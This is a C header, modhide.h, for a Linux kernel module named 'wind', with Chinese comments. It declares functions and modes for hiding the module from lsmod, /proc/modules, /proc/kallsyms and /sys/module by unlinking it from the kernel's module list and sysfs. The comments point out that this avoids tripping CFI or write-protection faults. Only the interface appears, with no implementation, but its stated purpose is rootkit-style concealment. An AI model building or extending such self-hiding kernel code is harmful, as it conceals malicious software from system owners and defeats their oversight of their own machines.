/*
 * modhide.h — 模块自隐藏 (摘 module 链表 + 摘 /sys/module)
 *
 * 目标:
 *   1. lsmod / cat /proc/modules 里看不到 wind
 *   2. /proc/kallsyms 里看不到 wind 的模块符号
 *   3. /sys/module/wind 目录不存在
 *
 * 两条都通过内核自己维护的全局结构摘掉, 不 patch 代码, 不改 rodata,
 * 因此不触发 CFI / 写保护页错误。
 */
#ifndef _WIND_MODHIDE_H_
#define _WIND_MODHIDE_H_

#define WIND_MODHIDE_OFF    0
#define WIND_MODHIDE_LIST   1   /* 只摘 module 链表 */
#define WIND_MODHIDE_FULL   2   /* 摘链表 + 摘 sysfs (默认) */

int  wind_modhide_init(void);     /* 加载末尾调用, 隐藏本模块 */
int  wind_modhide_restore(void);  /* 恢复 (rmmod 前必须先调用) */
int  wind_modhide_state(void);    /* 0=未隐藏 1=LIST 2=FULL */
void wind_modhide_exit(void);

#endif
